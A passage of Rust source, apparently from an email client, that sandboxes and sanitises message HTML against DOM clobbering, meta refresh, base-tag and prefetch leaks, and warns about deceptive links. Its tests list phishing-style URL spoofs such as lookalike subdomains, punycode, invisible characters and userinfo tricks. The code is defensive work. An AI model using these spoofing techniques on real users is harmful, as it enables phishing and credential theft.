<meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; style-src 'unsafe-inline' *; font-src * data:; img-src * data:; script-src 'unsafe-inline'; base-uri 'none'; frame-src 'self' about:; object-src 'none'; form-action 'none'\">\
<style>html,body{{margin:0;padding:0;height:100%;overflow:hidden}}</style></head><body><script>{shell_js}</script><script>{menu_js}</script></body></html>"
    )
}

/// The frame's sandbox: same origin (so the shell can tell when it is laid out), popups for
/// links (they open in the browser); scripts only for our own script. No modals: nothing in a
/// message may open a dialog (alert, confirm, print).
///
/// Decision (P0, C# D-071 asks for no `allow-scripts` ever): kept as is. A frame gets
/// `allow-scripts` only when our dark-mode or accessibility script runs in it, and then the
/// frame's CSP admits exactly that script by its sha256 (`script-src 'sha256-..'`), so a
/// message's own scripts, inline handlers and `javascript:` links still do not run. The C#
/// alternative (the shell runs the effect against the frame's document) was not taken because
/// it cannot be done safely without a real window to check it in:
///   * the shell's CSP forbids eval, so the script would have to be sent as a function literal
///     in `evaluate_script` and called with the frame's document, and the accessibility script
///     (src/a11y.rs `mail_script`, which this change may not touch) calls the bare global
///     `addEventListener('DOMContentLoaded', ..)`, so it needs a shim;
///   * the timing changes (a frame's own script runs at DOMContentLoaded after its blocking
///     stylesheets; the shell would poll), which can flash light mail or compute colours before
///     remote CSS applied, and the dark pass is the one thing that must not misfire;
///   * it moves message-DOM walking into the shell's privileged realm (it holds `window.ipc`).
/// What makes the current setup safe: the CSP hash (mail cannot add a script, and a mail
/// `<meta http-equiv=CSP>` can only narrow it), `sanitize_mail_html` (no `<base>`, no meta
/// refresh, no shadowing names, so even our script's `document.X` reads are the real ones),
/// and `base-uri 'none'`. Revisit when the shell-side variant can be tried in a live window.
fn sandbox(script: bool) -> &'static str {
    if script {
        "allow-same-origin allow-popups allow-popups-to-escape-sandbox allow-scripts"
    } else {
        "allow-same-origin allow-popups allow-popups-to-escape-sandbox"
    }
}

/// The open message was reported as phishing: no link in it leads anywhere (set when it renders).
static LINKS_OFF: AtomicBool = AtomicBool::new(false);

/// Tests that read the switch take this (it is process-wide).
#[cfg(test)]
pub static LINKS_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// A message reported as phishing is about to render (or not): its links are off from now on.
pub fn set_links_off(on: bool) { LINKS_OFF.store(on, Ordering::Relaxed); }

/// Whether the message on screen has its links turned off.
pub fn links_off() -> bool { LINKS_OFF.load(Ordering::Relaxed) }

#[derive(Debug, PartialEq)]
pub(crate) enum Nav { Allow, Browser, Cancel }

/// What to do with a top-level navigation of the mail view.
pub(crate) fn nav_decision(url: &str, locked: bool) -> Nav {
    let u = url.trim();
    let l = u.to_ascii_lowercase();
    // web links go to the browser (and the view stays), mailto: and files never load here
    if l.starts_with("http://") || l.starts_with("https://") { return Nav::Browser; }
    if crate::mailto::parse(u).is_some() || l.starts_with("file:") { return Nav::Cancel; }
    if !locked { return if l.starts_with("http") { Nav::Browser } else { Nav::Allow }; }
    // the message frames (srcdoc) and blank frames; the shell's own data: page loaded before
    // the lock, so after it nothing else may load here
    if l == "about:srcdoc" || l == "about:blank" { Nav::Allow } else { Nav::Cancel }
}

fn file_sandbox() -> &'static str { sandbox(false) }

/// A message frame's sandbox (the reader's WebView, src/ui/webview.rs).
pub(crate) fn mail_sandbox(script: bool) -> &'static str { sandbox(script) }

/// A key the email view caught and posts (`flags|key`), to replay in the native window so the
/// app's shortcuts work with the view focused: the modifiers (c, s, a) and the key. Anything
/// else the page sends is dropped (None).
pub fn parse_key(spec: &str) -> Option<(Vec<crate::ui_types::input::Modifier>, crate::ui_types::input::Key)> {
    use crate::ui_types::input::{Key, Modifier};
    let (flags, key) = spec.split_once('|')?;
    let key = match key {
        "Escape" => Key::Escape,
        "Delete" => Key::Delete,
        "F5" => Key::F5,
        "F9" => Key::F9,
        // only sent while the Files preview shows a file (previous / next file)
        "ArrowLeft" => Key::LeftArrow,
        "ArrowRight" => Key::RightArrow,
        k if k.chars().count() == 1 => Key::Text(k.to_string()),
        _ => return None,
    };
    let mut mods = vec![];
    if flags.contains('c') { mods.push(Modifier::Control); }
    if flags.contains('s') { mods.push(Modifier::Shift); }
    if flags.contains('a') { mods.push(Modifier::Alt); }
    Some((mods, key))
}

// ---- message HTML sanitising (the parts the frame's CSP and sandbox cannot do) ----

/// Tags `document` exposes by name (HTML "named access on Document"): a message with
/// `<img name="URL">` makes `document.URL` that element, `name="body"` makes `document.body`
/// it, `name="querySelectorAll"` replaces the method, and so on, for every member of
/// Document.prototype / Node / EventTarget (the shell and the dark script use URL, body,
/// documentElement, defaultView, readyState, head, createElement, querySelectorAll,
/// addEventListener, getComputedStyle). Rather than chase a list of names (a value can be
/// written with character references), `name` goes from all of these, and `id` from the ones
/// that are exposed by id as well (`object`). An `img` is exposed by id only together with a
/// name, which is gone, so ordinary `id`s on images (CSS hooks in newsletters) survive.
/// `image` is here too: the HTML parser rewrites that tag to `img`, so the literal `<image>`
/// must lose its `name` as well. A `<form>` does not appear here: its start tag is removed.
const NAMED_ACCESS_TAGS: &[&str] = &["img", "image", "embed", "object", "iframe", "applet", "frame"];
const NAMED_ACCESS_ID_TAGS: &[&str] = &["object", "applet"];

fn is_html_ws(b: u8) -> bool { matches!(b, b' ' | b'\t' | b'\n' | b'\r' | 0x0c) }

/// Remove from a message's HTML what would let it escape its frame's rules:
///  * `<base>` (it would move every relative URL; the frame's CSP also says `base-uri 'none'`),
///  * `<meta http-equiv=..>` of any kind (`refresh` redirects the frame; `set-cookie` and the
///    rest have no business in a message),
///  * `<form>` start tags: a form's controls are exposed on the form by name, so
///    `<form><input name=closest>` makes `form.closest` (and `name=style` makes `form.style`)
///    that control, which breaks the `el.closest('svg')` / `el.style` walks of the dark and
///    accessibility scripts. Without the form its controls are associated with nothing and
///    cannot shadow; the controls themselves stay, as does the inert `</form>`,
///  * `name` (and `id`) attributes that shadow `document` members (see `NAMED_ACCESS_TAGS`).
/// Every `<letter` in the text is looked at as a possible tag start, wherever it sits (inside a
/// comment, a quoted value, a textarea): over-removing from inert text is harmless, but a
/// scanner that disagreed with the browser about where a tag starts could be fooled. The
/// removals repeat until nothing changes, so deleting one tag cannot join the pieces around
/// it into a new one (`<me<base>ta http-equiv=refresh>`). Input made to cost too much
/// to scan is not rendered as HTML at all.
#[cfg(test)]
pub fn sanitize_mail_html(html: &str) -> String { sanitize_mail_html_opts(html, false) }

/// Style for a blocked remote picture (`blocked_images`): a quiet box of the size the message
/// gave it, in both themes, in place of the engine's broken-image glyph and alt text.
pub const BLOCKED_IMG_CSS: &str = "img[data-blocked]{display:inline-block;box-sizing:border-box;background:rgba(128,128,128,.16)!important;border-radius:2px;color:transparent;font-size:0;overflow:hidden;vertical-align:middle}";

/// The page's style for a picture the shell found failed (`data-broken`, in the shell's script):
/// it takes no room. Its alt text, if any, is a span the shell put after it. WebKit (macOS, Linux)
/// and Chromium otherwise draw a bordered box with a glyph at the picture's full given size.
/// (A failed `cid:` picture is marked `data-blocked` and drawn by `BLOCKED_IMG_CSS`.)
pub const BROKEN_IMG_CSS: &str = "img[data-broken]{display:none!important}";

/// `html` with each `<img>` that points at the web (`http:`, `https:` or `//`) made a placeholder
/// while remote content is blocked: its `src` and `srcset` are kept as `data-blocked-src` and
/// `data-blocked-srcset`, its `alt` becomes its `aria-label`, and the tag says `data-blocked` (`BLOCKED_IMG_CSS` draws it). The engine
/// would draw a broken-image glyph on a light box in both themes. A picture with no size of its
/// own is no box (a spacer stays a spacer). "Show images" shows the message again without this.
/// A picture whose `src` is the message's own (`data:` or `cid:`) and only its `srcset` (a
/// responsive picture's sharper copies) points at the web is no placeholder: only the `srcset`
/// is kept aside, and the local picture shows.
pub fn blocked_images(html: &str) -> std::borrow::Cow<'_, str> {
    let lower = html.to_ascii_lowercase();
    let b = html.as_bytes();
    let mut out = String::new();
    let mut at = 0;
    let mut from = 0;
    let starts = |a: &TagAttr, with: &[&str]| {
        let v = a.value(html).trim_start_matches(|c: char| c.is_ascii() && is_html_ws(c as u8)).to_ascii_lowercase();
        with.iter().any(|w| v.starts_with(w))
    };
    let web = |a: &TagAttr| (a.name == "src" || a.name == "srcset") && starts(a, &["http:", "https:", "//"]);
    while let Some(i) = lower[from..].find("<img").map(|k| k + from) {
        from = i + 4;
        if !b.get(i + 4).is_some_and(|&c| is_html_ws(c) || c == b'/' || c == b'>') { continue; }
        let Some((attrs, end)) = tag_attrs(html, i + 4) else { break };
        if !attrs.iter().any(web) { from = end; continue; }
        // the first src is the one the tokenizer keeps
        if attrs.iter().find(|a| a.name == "src").is_some_and(|a| starts(a, &["data:", "cid:"])) {
            out.push_str(&html[at..i + 4]);
            let mut cur = i + 4;
            for a in attrs.iter().filter(|a| web(a)) {
                out.push_str(&html[cur..a.start]);
                out.push_str("data-blocked-");
                out.push_str(&html[a.start..a.end]);
                cur = a.end;
            }
            out.push_str(&html[cur..end]);
            at = end;
            from = end;
            continue;
        }
        out.push_str(&html[at..i]);
        // rebuilt attribute by attribute: only an attribute's own name is renamed, so a value that
        // happens to contain ` alt=` or ` src=` is left alone; the alt text becomes a new, escaped
        // aria-label (the engine would draw it beside its glyph)
        out.push_str("<img data-blocked=\"1\"");
        let mut cur = i + 4;
        for a in &attrs {
            out.push_str(&html[cur..a.start]);
            cur = a.end;
            match a.name.as_str() {
                "alt" => {
                    let l = a.value(html).replace('&', "&amp;").replace('"', "&quot;").replace('<', "&lt;").replace('>', "&gt;");
                    out.push_str(&format!("role=\"img\" aria-label=\"{l}\""));
                }
                "src" | "srcset" => { out.push_str("data-blocked-"); out.push_str(&html[a.start..a.end]); }
                _ => out.push_str(&html[a.start..a.end]),
            }
        }
        out.push_str(&html[cur..end]);
        at = end;
        from = end;
    }
    if at == 0 { return std::borrow::Cow::Borrowed(html); }
    out.push_str(&html[at..]);
    std::borrow::Cow::Owned(out)
}

/// The Servo reader's first layer against remote content (docs/SERVO-READER-PLAN.md, "Remote
/// content"): `html` with every address Servo 0.9's speculative parser could fetch moved aside.
/// That prefetcher (started by the first `</script>`, ours or a message's) fetches `<img src>`,
/// `<link href>` and `<script src>` without checking the page's CSP, so with remote content off
/// those attributes must not reach Servo at all. It works by allowlist: an `<img>` (or `<image>`,
/// which the parser makes an `<img>`) keeps a `src` only when it is the message's own (`data:` or
/// `cid:`), so an entity-encoded web address goes aside too, and then says `data-blocked`
/// (`BLOCKED_IMG_CSS` draws the quiet box); a `srcset` is held to the same rule. Every `<link href>`
/// and `<script src>` goes aside.
///
/// Two passes find the tags: one reads the text as the tokenizer does (comments, end tags and the
/// raw text of `<script>`, `<style>` and the like hide nothing from it), the other takes every
/// `<img`, `<link` and `<script` wherever it stands, quoted values and comments included. A
/// renamed attribute changes no quote or bracket, so the second pass reads what the first read,
/// and a tag only one of them reads as real (foreign content, a `<style>` inside `<svg>`) is still
/// quieted. Anything the two miss is still refused by the embedder's hook (`webview/servo.rs`),
/// which refuses every web request of a show with remote content off; the CSP is the third check.
#[cfg(any(feature = "servo-reader", test))]
pub(crate) fn quiet_remote(html: &str) -> std::borrow::Cow<'_, str> {
    match quiet_pass(html, true) {
        std::borrow::Cow::Borrowed(_) => quiet_pass(html, false),
        std::borrow::Cow::Owned(once) => std::borrow::Cow::Owned(quiet_pass(&once, false).into_owned()),
    }
}

/// One pass of [`quiet_remote`]: `faithful` reads the text as the tokenizer does, else every
/// candidate tag is taken, wherever it stands.
#[cfg(any(feature = "servo-reader", test))]
fn quiet_pass(html: &str, faithful: bool) -> std::borrow::Cow<'_, str> {
    const RAW: &[&str] = &["script", "style", "xmp", "iframe", "noembed", "noframes", "noscript", "textarea", "title"];
    let b = html.as_bytes();
    let lower = html.to_ascii_lowercase();
    let mut edits: Vec<(usize, &'static str)> = Vec::new();
    let mut i = 0;
    while let Some(k) = html[i..].find('<').map(|k| k + i) {
        i = k + 1;
        let next = b.get(k + 1).copied();
        if faithful && next != Some(b'/') && !next.is_some_and(|c| c.is_ascii_alphabetic()) {
            // a comment ends at `-->` (or `--!>`), any other `<!` or `<?` at the next `>`
            let ends = if lower[k..].starts_with("<!--") {
                [lower[k + 2..].find("-->").map(|e| k + 2 + e + 3), lower[k + 4..].find("--!>").map(|e| k + 4 + e + 4)].into_iter().flatten().min()
            } else if matches!(next, Some(b'!' | b'?')) { lower[k..].find('>').map(|e| k + e + 1) } else { Some(k + 1) };
            let Some(e) = ends else { break };
            i = e;
            continue;
        }
        let close = next == Some(b'/');
        let n0 = if close { k + 2 } else { k + 1 };
        if !b.get(n0).is_some_and(u8::is_ascii_alphabetic) {
            if faithful && close {
                // `</>` is nothing; `</` and anything else is a comment to the next `>`
                let Some(e) = lower[k..].find('>').map(|e| k + e + 1) else { break };
                i = e;
            }
            continue;
        }
        let mut j = n0;
        while j < b.len() && !is_html_ws(b[j]) && b[j] != b'/' && b[j] != b'>' { j += 1; }
        let name = &lower[n0..j];
        let target = match name { "img" | "image" | "script" | "link" if !close => true, _ => false };
        if !faithful && !target { continue; }
        // a tag the text ends inside is no tag (and nothing after it is one)
        let Some((attrs, end)) = tag_attrs(html, j) else { break };
        if faithful { i = end; }
        if target {
            let img = name == "img" || name == "image";
            let own = |a: &TagAttr| {
                let v = a.value(html).trim_start_matches(|c: char| c.is_ascii() && is_html_ws(c as u8)).to_ascii_lowercase();
                v.starts_with("data:") || v.starts_with("cid:")
            };
            let wanted = if name == "link" { "href" } else { "src" };
            let aside: Vec<&TagAttr> = attrs.iter().filter(|a| (a.name == wanted || (img && a.name == "srcset")) && !(img && own(a))).collect();
            if !aside.is_empty() {
                // a picture whose own source went is a placeholder (one whose srcset alone went shows its local copy)
                let placeholder = img && attrs.iter().any(|a| a.name == "src" && !own(a)) && !attrs.iter().any(|a| a.name == "data-blocked");
                if placeholder { edits.push((j, " data-blocked")); }
                for a in aside {
                    edits.push((a.start, "data-blocked-"));
                }
            }
        }
        if !faithful || close { continue; }
        if name == "plaintext" { break; }
        // raw text: no tag until this element's own end tag
        if RAW.contains(&name) {
            let from = end;
            let found = lower[from..].match_indices("</").map(|(e, _)| from + e).find(|&e| {
                lower[e + 2..].starts_with(name) && b.get(e + 2 + name.len()).is_none_or(|&c| is_html_ws(c) || c == b'/' || c == b'>')
            });
            let Some(e) = found else { break };
            i = e;
        }
    }
    if edits.is_empty() { return std::borrow::Cow::Borrowed(html); }
    edits.sort_by_key(|&(pos, _)| pos);
    edits.dedup();
    let mut out = String::with_capacity(html.len() + edits.len() * 14);
    let mut copied = 0;
    for (pos, ins) in edits {
        if pos < copied { continue; }
        out.push_str(&html[copied..pos]);
        out.push_str(ins);
        copied = pos;
    }
    out.push_str(&html[copied..]);
    std::borrow::Cow::Owned(out)
}

/// Whether a reader page (`page()` in main.rs) was made with remote content allowed: its CSP
/// (main.rs `csp_with`) then lets pictures come from the web. The Servo reader lets web requests
/// through for such a show only.
pub(crate) fn page_allows_remote(page: &str) -> bool {
    const META: &str = "http-equiv=\"Content-Security-Policy\" content=\"";
    let Some(at) = page.find(META) else { return false };
    let policy = &page[at + META.len()..];
    let policy = &policy[..policy.find('"').unwrap_or(policy.len())];
    policy.split(';').any(|d| { let d = d.trim(); d.starts_with("img-src ") && d.split_whitespace().any(|s| s == "https:") })
}

/// Whether `html` has a `<link>` the sanitiser keeps as a stylesheet (`link_rel_is_stylesheet`)
/// whose `href` points at the web (`http:`, `https:` or `//`): the CSP blocks it until remote
/// content is allowed, so it is remote content as an image is.
pub(crate) fn has_remote_stylesheet(html: &str) -> bool {
    let lower = html.to_ascii_lowercase();
    let b = html.as_bytes();
    let mut from = 0;
    while let Some(i) = lower[from..].find("<link").map(|k| k + from) {
        from = i + 5;
        if !b.get(i + 5).is_some_and(|&c| is_html_ws(c) || c == b'/' || c == b'>') { continue; }
        let Some((attrs, end)) = tag_attrs(html, i + 5) else { break };
        from = end;
        // the first of a repeated attribute is the one the tokenizer keeps
        let first = |n: &str| attrs.iter().find(|a| a.name == n);
        if !first("rel").is_some_and(|a| link_rel_is_stylesheet(&html[a.start..a.end])) { continue; }
        let Some(href) = first("href") else { continue };
        let v = href.value(html).trim_start_matches(|c: char| c.is_ascii() && is_html_ws(c as u8)).to_ascii_lowercase();
        if v.starts_with("http:") || v.starts_with("https:") || v.starts_with("//") { return true; }
    }
    false
}

/// One attribute of a start tag as written: its lowercase name, where it starts and ends (value
/// included) and where its name ends.
pub(crate) struct TagAttr { pub(crate) name: String, pub(crate) start: usize, pub(crate) name_end: usize, pub(crate) end: usize }

impl TagAttr {
    /// The value without its quotes (empty for none), as written.
    pub(crate) fn value<'a>(&self, html: &'a str) -> &'a str {
        let rest = html[self.name_end..self.end].trim_start_matches(|c: char| c.is_ascii() && is_html_ws(c as u8));
        let Some(v) = rest.strip_prefix('=') else { return "" };
        let v = v.trim_start_matches(|c: char| c.is_ascii() && is_html_ws(c as u8));
        match v.chars().next() {
            Some(q @ ('"' | '\'')) => v[1..].strip_suffix(q).unwrap_or(&v[1..]),
            _ => v,
        }
    }
}

/// The attributes of the start tag whose name ends at `from`, split as the HTML tokenizer does
/// (as `sanitize_pass` does), and the index of the `>` that ends the tag. `None` when the text
/// ends first.
pub(crate) fn tag_attrs(s: &str, from: usize) -> Option<(Vec<TagAttr>, usize)> {
    let b = s.as_bytes();
    let mut attrs = Vec::new();
    let mut p = from;
    loop {
        while p < b.len() && (is_html_ws(b[p]) || b[p] == b'/') { p += 1; }
        if p >= b.len() { return None; }
        if b[p] == b'>' { return Some((attrs, p)); }
        let start = p;
        p += 1;
        while p < b.len() && !is_html_ws(b[p]) && b[p] != b'/' && b[p] != b'>' && b[p] != b'=' { p += 1; }
        let name_end = p;
        let name = s.get(start..p).unwrap_or("").to_ascii_lowercase();
        let mut q = p;
        while q < b.len() && is_html_ws(b[q]) { q += 1; }
        if q < b.len() && b[q] == b'=' {
            q += 1;
            while q < b.len() && is_html_ws(b[q]) { q += 1; }
            if q < b.len() && (b[q] == b'"' || b[q] == b'\'') {
                let quote = b[q];
                q += 1;
                while q < b.len() && b[q] != quote { q += 1; }
                if q >= b.len() { return None; }
                q += 1;
            } else {
                while q < b.len() && !is_html_ws(b[q]) && b[q] != b'>' { q += 1; }
            }
            p = q;
        }
        attrs.push(TagAttr { name, start, name_end, end: p });
    }
}

/// `sanitize_mail_html`, and with `links_off` (a message reported as phishing, `$phishing`) every
/// `<a>` and `<area>` also loses its address (`href`, `xlink:href`, and with them `target`,
/// `rel`, `ping`, `download`), so it cannot be clicked, opened in a new window or reached with
/// Tab; the page's style draws it as plain text that says it is off (Bulwark lib/phishing-links.ts).
pub fn sanitize_mail_html_opts(html: &str, links_off: bool) -> String {
    let mut cur = std::borrow::Cow::Borrowed(html);
    // each change makes the text shorter, so this ends; the cap only bounds the work
    for _ in 0..64 {
        match sanitize_pass(&cur, links_off) {
            Ok(None) => return cur.into_owned(),
            Ok(Some(next)) => cur = std::borrow::Cow::Owned(next),
            Err(()) => return format!("<pre>{}</pre>", crate::esc(html)),
        }
    }
    format!("<pre>{}</pre>", crate::esc(html))
}

/// One pass: `Ok(None)` when nothing needs removing, `Err` when the work budget ran out.
const LINK_OFF_ATTRS: &str = "title=\"Link disabled: this message was reported as phishing\" aria-disabled=\"true\" ";

/// A `rel=...` attribute (as written) says exactly "stylesheet": quotes, case and surrounding
/// spaces aside, nothing else (a character reference or another token makes it something else).
fn link_rel_is_stylesheet(attr: &str) -> bool {
    let Some((_, v)) = attr.split_once('=') else { return false };
    let v = v.trim_matches(|c: char| c.is_ascii() && is_html_ws(c as u8));
    let v = v.strip_prefix('"').and_then(|x| x.strip_suffix('"'))
        .or_else(|| v.strip_prefix('\'').and_then(|x| x.strip_suffix('\'')))
        .unwrap_or(v);
    v.trim_matches(|c: char| c.is_ascii() && is_html_ws(c as u8)).eq_ignore_ascii_case("stylesheet")
}

fn sanitize_pass(s: &str, links_off: bool) -> Result<Option<String>, ()> {
    let b = s.as_bytes();
    let mut budget: usize = b.len().saturating_mul(24).saturating_add(1 << 20);
    let mut dels: Vec<(usize, usize)> = Vec::new();
    // text that takes the place of the attribute deleted at that start (a turned-off link says so)
    let mut rep: std::collections::HashMap<usize, &'static str> = std::collections::HashMap::new();
    let mut i = 0;
    while i < b.len() {
        let Some(off) = b[i..].iter().position(|&c| c == b'<') else { break };
        i += off;
        if !b.get(i + 1).is_some_and(|c| c.is_ascii_alphabetic()) { i += 1; continue; }
        // tag name
        let mut j = i + 1;
        while j < b.len() && !is_html_ws(b[j]) && b[j] != b'/' && b[j] != b'>' { j += 1; }
        let name = s[i + 1..j].to_ascii_lowercase();
        // attributes: (lowercase name, start, end including its value)
        let mut attrs: Vec<(String, usize, usize)> = Vec::new();
        let mut p = j;
        let end = loop {
            while p < b.len() && (is_html_ws(b[p]) || b[p] == b'/') { p += 1; }
            if p >= b.len() { break b.len(); }
            if b[p] == b'>' { break p + 1; }
            let start = p;
            p += 1; // a leading '=' belongs to the name
            while p < b.len() && !is_html_ws(b[p]) && b[p] != b'/' && b[p] != b'>' && b[p] != b'=' { p += 1; }
            let aname = s.get(start..p).unwrap_or("").to_ascii_lowercase();
            let mut q = p;
            while q < b.len() && is_html_ws(b[q]) { q += 1; }
            if q < b.len() && b[q] == b'=' {
                q += 1;
                while q < b.len() && is_html_ws(b[q]) { q += 1; }
                if q < b.len() && (b[q] == b'"' || b[q] == b'\'') {
                    let quote = b[q];
                    q += 1;
                    while q < b.len() && b[q] != quote { q += 1; }
                    if q < b.len() { q += 1; }
                } else {
                    while q < b.len() && !is_html_ws(b[q]) && b[q] != b'>' { q += 1; }
                }
                p = q;
            }
            attrs.push((aname, start, p));
        };
        budget = budget.checked_sub(end - i).ok_or(())?;
        let has = |n: &str| attrs.iter().any(|a| a.0 == n);
        // a form's controls shadow its members by name (`form.closest`, `form.style`); both of
        // our in-frame scripts call those on every element. With the form gone its controls are
        // associated with nothing, so their names cannot shadow.
        // a <link> other than a stylesheet only warms up connections to the sender's hosts
        // (dns-prefetch, preconnect, prefetch, preload, prerender, modulepreload): DNS and TCP
        // reach the network even where the CSP blocks the fetch, so it goes. A stylesheet stays
        // (the CSP decides whether a remote one loads).
        let link_kept = || attrs.iter().find(|a| a.0 == "rel").is_some_and(|a| link_rel_is_stylesheet(&s[a.1..a.2]));
        // declarative shadow DOM (`<template shadowrootmode>`) would give a message a shadow tree whose
        // links the reader's own script never retargets: the template tag goes (its content becomes
        // ordinary content) and so does any shadowroot attribute
        for (n, a, e) in &attrs { if n.starts_with("shadowroot") { dels.push((*a, *e)); } }
        if name == "noscript" {
            // a <noscript> goes with what is in it (as the composer's sanitizer drops it): in a
            // frame without scripts its content is ordinary markup that shows (a "# " before a
            // command in a code block), with scripts it is text that does not; neither is mail
            let close = s[end..].to_ascii_lowercase().find("</noscript").map(|k| end + k);
            let stop = close.map(|c| s[c..].find('>').map_or(s.len(), |g| c + g + 1)).unwrap_or(s.len());
            dels.push((i, stop));
        } else if name == "template" || name == "base" || name == "form" || (name == "meta" && has("http-equiv")) || (name == "link" && !link_kept()) {
            dels.push((i, end));
        } else if links_off && (name == "a" || name == "area") {
            let dead = |n: &str| matches!(n, "href" | "xlink:href" | "target" | "rel" | "ping" | "download" | "tabindex");
            let first = attrs.iter().find(|a| dead(&a.0)).map(|a| a.1);
            for (n, a, e) in &attrs {
                // an earlier title would win over ours: it goes too
                if dead(n) || (first.is_some() && matches!(n.as_str(), "title" | "aria-disabled")) { dels.push((*a, *e)); }
            }
            // Bulwark phishing-links.ts: the link stays as text, says it is off and is marked disabled
            if let Some(a) = first { rep.insert(a, LINK_OFF_ATTRS); }
        } else if NAMED_ACCESS_TAGS.contains(&name.as_str()) {
            let id_too = NAMED_ACCESS_ID_TAGS.contains(&name.as_str());
            for (n, a, e) in &attrs {
                if n == "name" || (id_too && n == "id") { dels.push((*a, *e)); }
            }
        }
        // the next candidate may sit inside this tag's quoted values
        i += 1;
    }
    if dels.is_empty() { return Ok(None); }
    dels.sort_unstable();
    let mut out = String::with_capacity(s.len());
    let mut at = 0;
    for (a0, e) in dels {
        if e <= at { continue; }
        let a = a0.max(at);
        if !s.is_char_boundary(a) || !s.is_char_boundary(e) { continue; }
        out.push_str(&s[at..a]);
        if let Some(r) = rep.get(&a0) { out.push_str(r); }
        at = e;
    }
    out.push_str(&s[at..]);
    Ok(if out.len() == s.len() { None } else { Some(out) })
}

#[cfg(test)]
pub(crate) mod tests {
    use super::{nav_decision, parse_key, sanitize_mail_html as san, Nav};

    #[test]
    fn the_reader_only_posts_link_check_input_while_the_monitor_is_armed() {
        let js = super::SHELL_JS;
        assert!(js.contains("var linkCheck=false"));
        assert!(js.contains("if(linkCheck&&e.isTrusted)post('input')"));
        assert!(js.contains("linkCheck:function(on){linkCheck=on}"));
        assert!(js.contains("['pointerdown','keydown','compositionstart']"));
    }

    /// Shared parity fixtures between Rust (`webview::link_warning`) and `SHELL_JS` (`tipWarn`):
    /// (label, destination URL, visible text, expected warning).
    const LINK_TIP_PARITY_CASES: &[(&str, &str, &str, bool)] = &[
        // invalid / out-of-range / empty ports (M1)
        ("out-of-range port", "https://github.com.evil.com/login", "github.com:99999", true),
        ("empty port", "https://github.com.evil.com/login", "github.com:", true),
        ("non-numeric port", "https://github.com.evil.com/login", "github.com:abc", false),
        ("valid port match", "https://github.com/login", "github.com:443", false),
        // fail-safe schemed authorities & trailing-dot IPv4 (M1 round 3)
        ("percent-encoded scheme host", "https://evil.com/login", "https://%67ithub.com/login", true),
        ("percent-encoded dot with scheme", "https://evil.com/login", "https://www%2egithub.com/login", true),
        ("backslash in schemed authority", "https://evil.com/login", r"https://github.com\login.php", true),
        ("ipv4 trailing dot mismatch", "https://evil.com/login", "https://192.168.1.1./admin", true),
        ("ipv4 trailing dot match", "https://192.168.1.1/admin", "https://192.168.1.1./admin", false),
        // invisible characters, which IDNA drops
        ("zero-width space after domain", "https://evil.com/login", "github.com\u{200b}", true),
        ("soft hyphen in domain", "https://evil.com/login", "github.c\u{ad}om", true),
        ("zero-width space, same site", "https://github.com/login", "github.com\u{200b}", false),
        // Unicode / IDN domains
        ("unicode idn mismatch", "https://evil.example/x", "bücher.de", true),
        ("unicode idn tld with scheme", "https://evil.example/x", "https://münchen.рф/a", true),
        ("bare idn tld without scheme", "https://evil.example/x", "münchen.рф", false),
        ("punycode destination", "https://xn--pypal-4ve.com/", "PayPal", true),
        // trailing punctuation
        ("angle brackets and dot", "https://evil.example/login", "<https://paypal.com/login>.", true),
        ("paren and comma", "https://evil.example/login", "paypal.com),", true),
        // malformed bare authorities & IP edge cases
        ("backslash in bare authority", "https://evil.example/x", r"github.com\evil", false),
        ("percent-encoded dot bare", "https://evil.example/x", "github%2ecom", false),
        ("shorthand ipv4", "https://evil.example/x", "1.2", false),
        ("ipv4 with out-of-range port", "https://evil.example/x", "1.2.3.4:99999", true),
        // userinfo / email
        ("email text", "https://evil.example/x", "help@paypal.com", false),
        ("userinfo in destination", "https://paypal.com@evil.example/x", "Sign in", true),
        // subdomain tricks & trailing DNS dots
        ("subdomain spoof", "https://paypal.com.evil.ru/", "www.paypal.com", true),
        ("same registrable subdomain", "https://click.mail.paypal.com/x?y", "www.paypal.com", false),
        ("same registrable trailing dot", "https://github.com./x", "github.com", false),
        ("trailing dot mismatch", "https://github.com.evil.com./login", "paypal.com", true),
        // ordinary neutral text & filenames
        ("filename", "https://evil.example/report.pdf", "report.pdf", false),
        ("filename in sentence", "https://evil.example/a", "open report.pdf now", false),
        ("plain text", "https://evil.example/a", "Click here", false),
        ("read more", "https://evil.example/a", "Read more", false),
        ("version notes", "https://evil.example/a", "v1.2 notes", false),
        ("abbreviation in sentence", "https://evil.example/a", "e.g. this", false),
    ];

    #[test]
    fn link_tip_delays_hover_and_cancels_timer_on_hide_paths() {
        let js = super::SHELL_JS;
        // hover waits ~600 ms; keyboard focus shows immediately only when modality is keyboard (L4)
        assert!(js.contains("addL.call(d,'mouseover',function(e){tipFor(e.target,0)},true)"));
        assert!(js.contains("addL.call(d,'focusin',function(e){if(tipKey)tipFor(e.target,1);noteEng(f)},true)"));
        assert!(js.contains("function kd(e,f){tipKey=true;"));
        assert!(js.contains("addL.call(d,'pointerdown',function(){tipKey=false;noteEng(f)},true);addL.call(d,'mousedown',function(){tipKey=false},true);"));
        assert!(js.contains("if(now){tipShow(l)}else{tipT=setTimeout(function(){tipT=0;tipShow(l)},600)}"));
        // tipHide cancels any pending timer and clears tracked anchor element (L3)
        assert!(js.contains("function tipHide(){if(tipT){clearTimeout(tipT);tipT=0}tipA=null;if(tip)tip.style.display='none'}"));
        // tracks the actual anchor element so adjacent identical anchors reset the timer (L3)
        assert!(js.contains("var a=linkEl(t),l=a?webLink(a):null;if(!l){tipHide();return}"));
        assert!(js.contains("if(!now&&a===tipA&&(tipT||(tip&&tip.style.display!=='none')))return;"));
        assert!(js.contains("if(tipT){clearTimeout(tipT);tipT=0}if(tip)tip.style.display='none';tipA=a;"));
        // every hide path cancels the pending timer via tipHide()
        for path in [
            "addL.call(d,'mouseout',function(e){if(!e.relatedTarget||linkEl(e.relatedTarget)!==tipA)tipHide()},true)",
            "addL.call(d,'focusout',function(){tipHide()},true)",
            "addL.call(d,'scroll',function(){tipHide();",
            "function away(bg){codeClear();tipHide();",
            "tipHide();selOn=false;var old=cur;",
            "blank:function(bg){seq++;codeClear();tipHide();",
            "park:function(){codeClear();tipHide();",
            "at:function(y,keep){tipHide();",
        ] {
            assert!(js.contains(path), "missing hide path: {path}");
        }
    }

    #[test]
    fn link_tip_uses_translucent_pill_and_only_expands_on_warning() {
        let js = super::SHELL_JS;
        // translucent pill derived from page background (no old dark opaque #2b2b2b box)
        assert!(!js.contains("background:#2b2b2b"), "old dark opaque bubble should be replaced");
